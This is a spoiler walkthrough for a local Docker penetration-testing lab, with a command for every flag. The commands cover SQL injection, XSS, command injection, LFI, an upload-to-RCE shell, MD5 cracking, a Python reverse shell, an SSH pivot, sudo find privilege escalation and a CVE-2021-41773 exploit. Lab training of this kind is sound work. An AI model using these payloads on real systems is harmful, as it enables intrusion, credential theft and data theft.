# BlackBox — Full Walkthrough (SPOILERS)

Every flag, in chain order, with the exact commands, the tool used, and the expected result.
Assumes the lab is running (`docker compose up --build -d`) and you're on the Docker host (Kali).
Set a shortcut first:

```bash
WEB=http://localhost:8080      # web app
LEG=http://localhost:8081      # legacy Apache 2.4.49 box
```

> Two paths appear throughout: a **quick path** (curl one-liners, deterministic) and the
> **proper path** (interactive shells / tools) that teaches the real skill. Do the proper path
> at least once.

---

## Stage 0 — OSINT · FLAG-01

**Goal:** read what the site leaks in its own HTML.

```bash
curl -s $WEB/team | grep -i flag          # HTML comment in the team page
curl -s $WEB/ | grep -i todo              # dev note pointing at /backup
```

Expected: `FLAG-01: BLACKBOX{osint_starts_with_view_source}` and a TODO mentioning `/backup`.
Note the username scheme comment (`first-initial+lastname`) — that's your future userlist:
`jokoro, alice, jdoe, sara`.

*Tool:* `curl` / browser view-source. In a browser: right-click → View Source.

---

## Stage 1 — Recon · FLAG-02

**Goal:** map hosts/ports and read service banners.

```bash
nmap -sV -p 8080,8081,3306 localhost         # versions of the three host-mapped services
curl -sI $WEB | grep -iE 'server|x-powered'  # the web app's (spoofed) old banner
curl -s $LEG/ | grep -i flag                 # legacy landing page comment
```

Expected: nmap shows `Apache httpd 2.4.49` on 8081 and `MySQL 5.7.x` on 3306; the web header
claims `Apache/2.4.49 (Unix) PHP/5.6.40`. Legacy page returns
`FLAG-02: BLACKBOX{recon_reads_the_banner}`.

*Tools:* `recon-nmap`, `recon-curl`. (Later, from a foothold, run your `ipsweeper`/`portscanner`
against `172.30.0.0/24` to find the unpublished internal host.)

---

## Stage 2 — Enumeration · FLAG-03

**Goal:** brute directories, find the leaked backup.

```bash
gobuster dir -u $WEB -w /usr/share/wordlists/dirb/common.txt -q
curl -s $WEB/robots.txt                    # discloses /backup
curl -s $WEB/backup/app.py.bak             # leaked "old" source
```

Expected: `robots.txt` lists `/backup`; the `.bak` reveals DB creds `webapp:webapp_p4ss` and
`FLAG-03: BLACKBOX{b4ckup_f1les_are_recon_gold}`.

*Tools:* `enum-gobuster`, `enum-nikto` (`nikto -h $WEB`), `enum-whatweb` (`whatweb $WEB`).

---

## Stage 3 — Initial access (OWASP Top 10)

### 3a. SQL injection — auth bypass (foothold as admin)

The login query is `... WHERE username='<u>' AND password=MD5('<p>')`. Comment out the password:

```bash
curl -s -c cookies.txt \
  --data-urlencode "username=admin'-- -" \
  --data-urlencode "password=x" $WEB/login -o /dev/null
curl -s -b cookies.txt $WEB/dashboard | grep -i role     # Role: admin
```

You now hold an **admin session** in `cookies.txt` (needed for IDOR and command injection).

*Tool:* `web-burpsuite` (send the login request to Repeater and edit the field) — do it once by hand.

### 3b. SQL injection — UNION dump · FLAG-04

`/search` runs `SELECT name, price FROM products WHERE name LIKE '%<q>%'` — two columns.

```bash
# manual
curl -s -G $WEB/search --data-urlencode "q=' UNION SELECT flag,1 FROM secret_flags-- -" | grep -i blackbox
# automated
sqlmap -u "$WEB/search?q=test" --batch --dump -T secret_flags
```

Expected: `FLAG-04: BLACKBOX{un10n_based_sql1_dump_complete}`.

*Tools:* manual UNION, then `web-sqlmap` to confirm/automate.

### 3c. Reflected XSS · FLAG-05

`q` is echoed unescaped. Open in a **browser** (curl won't execute JS):

```
http://localhost:8080/search?q=<script>alert('FLAG-05-reflected')</script>
```

Expected: the alert fires → behaviour proven.

### 3d. Stored XSS · FLAG-06

```bash
curl -s $WEB/feedback --data-urlencode "msg=<script>alert('FLAG-06-stored')</script>" -o /dev/null
```

Then open `http://localhost:8080/feedback` in a browser → the stored payload executes on load.

### 3e. IDOR · FLAG-07

Any logged-in session can read another user's record by walking `?id=`:

```bash
curl -s -b cookies.txt "$WEB/profile?id=1" | grep -i flag   # id=1 = admin
```

Expected: `FLAG-07: BLACKBOX{id0r_let_me_read_your_profile}`.

### 3f. SSRF · FLAG-08

`/fetch` retrieves any URL **server-side**, so it can reach hosts you can't:

```bash
curl -s -G $WEB/fetch --data-urlencode "url=http://172.30.0.20/" | grep -i flag
```

Expected: the internal legacy page comes back (containing FLAG-02) — proving the server fetched an
internal-network host on your behalf. (See IMPROVEMENTS.md for adding a dedicated SSRF-only flag.)

### 3g. Command injection · FLAG-09

`/tools` (admin only) concatenates your input into a shell `ping`. Chain a command:

```bash
# proper: via the admin panel
curl -s -b cookies.txt $WEB/tools --data-urlencode "host=127.0.0.1; cat /flag.txt" | grep -i flag
# shortcut: the debug run endpoint
curl -s -G $WEB/run --data-urlencode "cmd=cat /flag.txt"
```

Expected: `FLAG-09: BLACKBOX{c0mmand_1nject10n_is_a_free_shell}`.

### 3h. LFI · FLAG-10

`/page?file=` opens arbitrary paths:

```bash
curl -s -G $WEB/page --data-urlencode "file=secret.txt"           # the planted flag
curl -s -G $WEB/page --data-urlencode "file=../../../etc/passwd"  # traversal proof
```

Expected: `FLAG-10: BLACKBOX{lf1_reads_wh4t_it_should_not}`, then the passwd file.

### 3i. Unrestricted upload → code execution · FLAG-11

Upload a script, then execute it on the container:

```bash
echo 'import subprocess; print(subprocess.getoutput("cat /srv/flag_upload.txt"))' > shell.py
curl -s -b cookies.txt -F "file=@shell.py" $WEB/upload
curl -s -G $WEB/run --data-urlencode "cmd=python3 /app/uploads/shell.py"
```

Expected: `FLAG-11: BLACKBOX{unrestr1cted_upl0ad_equals_rce}`. This is your **web RCE toehold** —
Stage 5 pivots from here.

---

## Stage 4 — Credential discovery · FLAG-12

Dump the users table over the same SQLi, then crack the MD5s.

```bash
# dump username:hash pairs
curl -s -G $WEB/search --data-urlencode "q=' UNION SELECT username,password FROM users-- -" \
  | grep -oE '[a-z_]+ — \$[a-f0-9]{32}'
```

Save them as `hashes.txt` in `user:hash` form, e.g.:

```
admin:6c448f95161641f3804a7df4dead3686
alice:482c811da5d5b4bc6d497ffa98491e38
jdoe:e185aee3477b7e777944ea1644a0b646
sara:21ca4318f03e978629157d88ef647031
svc_report:0d107d09f5bbe40cade3de5c71e9e9b7
```

Crack — rockyou gets the common ones; the included `wordlists/blackbox.txt` gets the themed ones
(this mirrors building a targeted list from OSINT):

```bash
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=raw-md5 --wordlist=wordlists/blackbox.txt hashes.txt
john --show --format=raw-md5 hashes.txt
# hashcat equivalent:
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt wordlists/blackbox.txt
```

Expected cracks: `alice:password123`, `svc_report:letmein`, `sara:summer2023`,
`admin:Bl4ckB0x2024`, and the key one — **`jdoe:Winter2024!`**. First successful crack = FLAG-12.

*Tools:* `cred-john`, `cred-hashcat`. (Alt: `cred-hydra` to brute the login directly:
`hydra -L users.txt -P wordlists/blackbox.txt localhost -s 8080 http-post-form "/login:username=^USER^&password=^PASS^:Invalid"`.)

---

## Stage 5 — Lateral movement · FLAG-13

The `internal` host (`172.30.0.30:22`) has **no host port** — reach it from your web foothold using
jdoe's reused password.

### Proper path — reverse shell + TTY + pivot (learn this)

1. Listener on your host:
   ```bash
   nc -lvnp 4444
   ```
2. Fire a Python reverse shell from the web RCE. The container reaches your host at the bridge
   gateway `172.30.0.1` (on Docker Desktop use `host.docker.internal`):
   ```bash
   curl -s -G $WEB/run --data-urlencode \
     "cmd=python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"172.30.0.1\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\"])'"
   ```
3. In the caught shell, upgrade to a full TTY:
   ```bash
   python3 -c 'import pty;pty.spawn("/bin/bash")'
   # Ctrl-Z, then on host:  stty raw -echo; fg   then press Enter twice
   export TERM=xterm
   ```
4. Pivot to the internal box with the cracked creds:
   ```bash
   ssh -o StrictHostKeyChecking=no jdoe@172.30.0.30      # password: Winter2024!
   cat ~/user.txt
   ```

### Quick path — non-interactive over the RCE

```bash
curl -s -G $WEB/run --data-urlencode \
 "cmd=sshpass -p 'Winter2024!' ssh -o StrictHostKeyChecking=no jdoe@172.30.0.30 'cat /home/jdoe/user.txt'"
```

Expected: `FLAG-13: BLACKBOX{cr3dential_reuse_moves_you_sideways}`.

*New skills:* reverse shells beyond Metasploit, TTY upgrade, SSH pivot. For tunnelling your Kali
tools through the foothold, learn `proxychains` + `ssh -D 1080 jdoe@172.30.0.30`, or `chisel`/`ligolo-ng`.

---

## Stage 6 — Privilege escalation · FLAG-14

As `jdoe` on the internal box:

```bash
sudo -l                    # (root) NOPASSWD: /usr/bin/find
```

`find` is a GTFOBins binary — abuse the `-exec` to spawn a root shell:

```bash
sudo find . -exec /bin/sh \; -quit
# now root:
id
cat /root/root.txt
```

Expected: `FLAG-14: BLACKBOX{sud0_find_gtfobins_to_root}`.

Non-interactive equivalent (read the flag directly as root):

```bash
sudo find /home -maxdepth 0 -exec cat /root/root.txt \;
```

*New tools to try here first:* upload/run `linpeas.sh` (auto-enumerates this exact misconfig) and
`pspy` (watch processes/cron). `sudo -l` was the fast route this time.

---

## Stage 7 — Sensitive-data access · FLAG-15

Still root on the internal box — grab the crown jewels:

```bash
cat /root/crown_jewels/FINAL_FLAG.txt
cat /root/crown_jewels/customers.csv        # fake PII you'd cite as impact in the report
```

Expected: `FLAG-15: BLACKBOX{cr0wn_jewels_exfiltrated_game_over}`. Chain complete: OSINT → root → data.

---

## Bonus — Apache 2.4.49 CVE-2021-41773 (legacy box)

**Path-traversal file read:**

```bash
curl -s --path-as-is "$LEG/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd"
curl -s --path-as-is "$LEG/cgi-bin/.%2e/.%2e/.%2e/.%2e/flag_legacy.txt"
```

**Traversal-to-RCE (mod_cgi enabled):**

```bash
curl -s --path-as-is --data "echo;id" \
  "$LEG/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh"
```

**Metasploit:**

```
msfconsole -q
use exploit/multi/http/apache_normalize_path_rce
set RHOSTS 127.0.0.1
set RPORT 8081
set SSL false
run
```

Expected: `/etc/passwd` contents, `FLAG-legacy: BLACKBOX{cve_2021_41773_path_traversal}`, and `id`
returning the Apache user — the same CVE your Aegis scanner should flag from the version banner.

---

## Scanner validation (do this alongside the manual run)

```bash
# your framework
python3 aegis.py --target http://localhost:8080
python3 aegis.py --target http://localhost:8081
# baseline comparison
zap-baseline.py -t http://localhost:8080
```

Record each finding as Aegis / ZAP / Burp-confirmed in `reports/REPORT_TEMPLATE.md` → Appendix A.
That comparison table is the deliverable that proves Aegis works.
